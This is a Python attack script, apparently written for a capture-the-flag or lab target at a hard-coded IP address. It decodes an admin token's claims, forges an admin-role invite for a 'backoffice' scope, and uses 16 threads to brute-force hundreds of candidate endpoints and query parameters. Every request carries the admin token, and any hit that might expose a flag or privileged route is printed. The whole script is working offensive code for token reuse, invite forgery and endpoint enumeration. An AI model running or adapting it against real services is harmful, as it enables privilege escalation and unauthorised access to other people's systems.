import json,urllib.request,urllib.error,concurrent.futures,time,sys,base64,hmac,hashlib
sys.path.insert(0,'.')
import invite_client as ic
B="http://20.207.193.56:8796"
ADMIN=open('admin_token.txt').read().strip()
claims=json.loads(base64.urlsafe_b64decode(ADMIN.split('.')[1]+'='*(-len(ADMIN.split('.')[1])%4)))
SIG=claims["adm_sig"]; EMAIL=claims["email"]
now=int(time.time())
inv=ic.make_invite({"email":EMAIL,"role":"admin","scope":"backoffice","exp":now+1800})
print("invite",inv[:60],flush=True)
words=[l.strip() for l in open('room_compounds.txt') if l.strip()]
words += ["accept","verify","validate","check","redeem","use","consume","claim","upgrade","room","rooms","enter","access","decisions","decision","flag","status","info","preview","list","create","issue","sign","decode","inspect","whoami","me","session","grant","proof","prove","reach","join","open","unlock","admit","entry","ticket","pass","admission","invitation","invite","verify-invite","check-invite","accept-invite","new","generate","mint","forge","validate-invite","room-token","room_token","access-token","backoffice","admin","dashboard","config","key","keys","secret","token"]
words=sorted(set(words))
paths=set()
for w in words:
    paths.add("/api/invite/"+w); paths.add("/api/invite/"+w+"/"); paths.add("/invite/"+w)
# ticket paths/queries on candidate room routes
routes=["/room","/api/room","/decisions","/api/decisions","/backoffice","/api/backoffice","/admin","/api/admin","/internal","/api/internal","/flag","/api/flag","/dashboard","/","/api/invite/accept"]
qs=["invite","invite_token","ticket","pass","room_token","access_token","key","token","auth","proof"]
for r in routes:
    for q in qs:
        paths.add(r+"?"+q+"="+inv)
    for v in [inv,SIG]:
        paths.add(r+"/"+v)
    paths.add(r+"?adm_sig="+SIG+"&email="+EMAIL)
paths=sorted(paths)
print("paths",len(paths),flush=True)
def get(p):
    req=urllib.request.Request(B+p,headers={"Cookie":"ct_session="+ADMIN,"Authorization":"Bearer "+ADMIN})
    for _ in range(2):
        try:
            with urllib.request.urlopen(req,timeout=12) as r: return p,r.status,r.read(200)
        except urllib.error.HTTPError as e: return p,e.code,e.read(200)
        except Exception: time.sleep(0.3)
    return p,-1,b""
hits=0
with concurrent.futures.ThreadPoolExecutor(max_workers=16) as ex:
    for p,st,b in ex.map(get,paths):
        if st!=-1 and st!=404 and b"404 Not Found" not in b:
            hits+=1; print("HIT",st,p[:150],repr(b[:180]),flush=True)
print("DONE hits",hits,flush=True)
